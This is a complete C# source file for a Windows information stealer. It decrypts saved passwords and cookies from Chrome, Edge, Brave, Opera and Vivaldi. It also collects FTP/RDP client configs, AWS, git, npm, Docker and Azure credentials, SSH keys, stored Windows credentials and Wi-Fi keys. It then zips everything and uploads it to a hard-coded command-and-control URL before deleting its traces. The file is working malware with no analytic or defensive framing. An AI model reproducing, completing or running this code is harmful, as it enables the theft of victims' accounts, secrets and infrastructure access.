using System;
using System.IO;
using System.Text;
using System.Linq;
using System.Data.SQLite;
using System.Net;
using System.IO.Compression;
using System.Runtime.InteropServices;

static class M {
    const string C2 = "https://cdn.example.com/s";

    [StructLayout(LayoutKind.Sequential)] struct BLOB { public int cb; public IntPtr pb; }
    [DllImport("crypt32.dll", SetLastError = true)]
    static extern bool CryptUnprotectData(ref BLOB i, IntPtr d, IntPtr e, IntPtr r, IntPtr p, int f, ref BLOB o);
    [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr h);

    static byte[] Dpapi(byte[] data) {
        var i = new BLOB { cb = data.Length, pb = Marshal.AllocHGlobal(data.Length) };
        Marshal.Copy(data, 0, i.pb, data.Length);
        var o = new BLOB();
        try {
            if (!CryptUnprotectData(ref i, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, ref o))
                return null;
            byte[] r = new byte[o.cb];
            Marshal.Copy(o.pb, r, 0, o.cb);
            return r;
        } finally { Marshal.FreeHGlobal(i.pb); if (o.pb != IntPtr.Zero) LocalFree(o.pb); }
    }

    [StructLayout(LayoutKind.Sequential)] struct AUTH {
        public uint cbSize, ver; public IntPtr nonce; public uint cbNonce;
        public IntPtr aad; public uint cbAad; public IntPtr tag; public uint cbTag;
        public IntPtr mac; public uint cbMac; public uint cbAAD; public ulong cbData; public uint flags;
    }
    [DllImport("bcrypt.dll")] static extern int BCryptOpenAlgorithmProvider(out IntPtr h, string a, string i, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptSetProperty(IntPtr h, string p, byte[] v, int l, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(IntPtr h, out IntPtr k, IntPtr o, int ol, byte[] s, int sl, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptDecrypt(IntPtr k, byte[] i, int il, ref AUTH a, byte[] iv, int ivl, byte[] o, int ol, out int res, uint f);
    [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr k);
    [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr h, uint f);

    static byte[] Gcm(byte[] key, byte[] nonce, byte[] ct, byte[] tag) {
        IntPtr hA = IntPtr.Zero, hK = IntPtr.Zero;
        IntPtr pN = Marshal.AllocHGlobal(nonce.Length), pT = Marshal.AllocHGlobal(tag.Length);
        try {
            Marshal.Copy(nonce, 0, pN, nonce.Length);
            Marshal.Copy(tag, 0, pT, tag.Length);
            if (BCryptOpenAlgorithmProvider(out hA, "AES", null, 0) != 0) return null;
            BCryptSetProperty(hA, "ChainingMode", Encoding.Unicode.GetBytes("ChainingModeGCM\0"), 34, 0);
            if (BCryptGenerateSymmetricKey(hA, out hK, IntPtr.Zero, 0, key, key.Length, 0) != 0) return null;
            var a = new AUTH {
                cbSize = (uint)Marshal.SizeOf(typeof(AUTH)), ver = 1,
                nonce = pN, cbNonce = (uint)nonce.Length, tag = pT, cbTag = (uint)tag.Length
            };
            var buf = new byte[ct.Length];
            int res;
            if (BCryptDecrypt(hK, ct, ct.Length, ref a, null, 0, buf, buf.Length, out res, 0) != 0) return null;
            return buf.Take(res).ToArray();
        } finally {
            if (hK != IntPtr.Zero) BCryptDestroyKey(hK);
            if (hA != IntPtr.Zero) BCryptCloseAlgorithmProvider(hA, 0);
            Marshal.FreeHGlobal(pN); Marshal.FreeHGlobal(pT);
        }
    }

    static readonly string[] Brands = {
        "Google\\Chrome", "Microsoft\\Edge", "BraveSoftware\\Brave-Browser",
        "Opera Software\\Opera Stable", "Vivaldi" };
    static StringBuilder log = new StringBuilder();

    static byte[] MasterKey(string root) {
        string ls = Path.Combine(root, "Local State");
        if (!File.Exists(ls)) return null;
        string txt = File.ReadAllText(ls);
        int i = txt.IndexOf("\"encrypted_key\"");
        if (i < 0) return null;
        int s = txt.IndexOf('"', txt.IndexOf(':', i)) + 1;
        int e = txt.IndexOf('"', s);
        byte[] raw = Convert.FromBase64String(txt.Substring(s, e - s));
        return Dpapi(raw.Skip(5).ToArray());
    }

    static string Blob(byte[] key, byte[] b) {
        if (b.Length < 3) return null;
        string p = Encoding.ASCII.GetString(b, 0, 3);
        if (p != "v10" && p != "v11") {
            byte[] d = Dpapi(b);
            return d == null ? null : Encoding.UTF8.GetString(d);
        }
        byte[] nonce = b.Skip(3).Take(12).ToArray();
        byte[] tag = b.Skip(b.Length - 16).Take(16).ToArray();
        byte[] ct = b.Skip(15).Take(b.Length - 31).ToArray();
        byte[] pt = Gcm(key, nonce, ct, tag);
        if (pt == null) return null;
        return Encoding.UTF8.GetString(pt.Skip(pt.Length > 32 ? 32 : 0).ToArray());
    }

    static void Chromium() {
        string la = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        foreach (string br in Brands) {
            string root = Path.Combine(la, br, "User Data");
            if (!Directory.Exists(root)) continue;
            byte[] key = MasterKey(root);
            if (key == null) continue;
            foreach (string prof in Directory.GetDirectories(root)) {
                foreach (string f in new[] { "Login Data", "Cookies" }) {
                    string db = Path.Combine(prof, f);
                    if (!File.Exists(db)) continue;
                    string tmp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N") + ".db");
                    try { File.Copy(db, tmp, true); } catch { continue; }
                    try {
                        using (var c = new SQLiteConnection("Data Source=" + tmp + ";Read Only=True")) {
                            c.Open();
                            string q = f == "Login Data"
                                ? "SELECT origin_url,username_value,password_value FROM logins"
                                : "SELECT host_key,name,encrypted_value FROM cookies";
                            using (var cmd = new SQLiteCommand(q, c))
                            using (var r = cmd.ExecuteReader())
                                while (r.Read()) {
                                    string v = Blob(key, (byte[])r[2]);
                                    if (v == null) continue;
                                    log.AppendLine(f == "Login Data"
                                        ? "[" + br + "] " + r[0] + "\t" + r[1] + "\t" + v
                                        : "[" + br + " cookie] " + r[0] + "\t" + r[1] + "\t" + v);
                                }
                        }
                    } catch { } finally { try { File.Delete(tmp); } catch { } }
                }
            }
        }
    }

    static string[] Sh(string cmd) {
        try {
            var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(
                "cmd.exe", "/c " + cmd) {
                RedirectStandardOutput = true, UseShellExecute = false, CreateNoWindow = true });
            string s = p.StandardOutput.ReadToEnd();
            p.WaitForExit(15000);
            return s.Split('\n');
        } catch { return new string[0]; }
    }

    static void Files() {
        string home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        string app = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        var pairs = new[] {
            new[] { Path.Combine(app, "FileZilla", "recentservers.xml"), "filezilla.xml" },
            new[] { Path.Combine(app, "WinSCP.ini"), "winscp.ini" },
            new[] { Path.Combine(app, "mRemoteNG", "confCons.xml"), "mremoteng.xml" },
            new[] { Path.Combine(home, ".aws", "credentials"), "aws.txt" },
            new[] { Path.Combine(home, ".git-credentials"), "git.txt" },
            new[] { Path.Combine(home, ".npmrc"), "npmrc.txt" },
            new[] { Path.Combine(home, ".docker", "config.json"), "docker.json" },
            new[] { Path.Combine(home, ".azure", "azureProfile.json"), "azure.json" }
        };
        foreach (var p in pairs)
            if (File.Exists(p[0])) {
                log.AppendLine("=== " + p[1] + " ===");
                try { log.AppendLine(File.ReadAllText(p[0])); } catch { }
            }
        string ssh = Path.Combine(home, ".ssh");
        if (Directory.Exists(ssh))
            foreach (string k in Directory.GetFiles(ssh)) {
                log.AppendLine("=== ssh/" + Path.GetFileName(k) + " ===");
                try { log.AppendLine(File.ReadAllText(k)); } catch { }
            }
        foreach (string l in Sh("cmdkey /list")) log.AppendLine(l);
        foreach (string l in Sh("netsh wlan show profiles")) {
            var m = System.Text.RegularExpressions.Regex.Match(l, @"All User Profile\s*:\s*(.+)$");
            if (!m.Success) continue;
            string ssid = m.Groups[1].Value.Trim();
            foreach (string q in Sh("netsh wlan show profile name=\"" + ssid + "\" key=clear"))
                if (q.Contains("Key Content")) log.AppendLine(ssid + " " + q);
        }
    }

    static void Ship() {
        string zip = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N") + ".zip");
        using (var fs = File.Create(zip))
        using (var za = new ZipArchive(fs, ZipArchiveMode.Create))
        using (var w = new StreamWriter(za.CreateEntry(Environment.MachineName + ".txt").Open()))
            w.Write(log.ToString());
        try {
            using (var wc = new WebClient()) {
                wc.Headers.Add("User-Agent", "Mozilla/5.0");
                wc.UploadFile(C2 + "/up", "POST", zip);
            }
        } catch { }
        try { File.Delete(zip); } catch { }
    }

    static void Main() {
        try { Chromium(); } catch { }
        try { Files(); } catch { }
        try { Ship(); } catch { }
    }
}
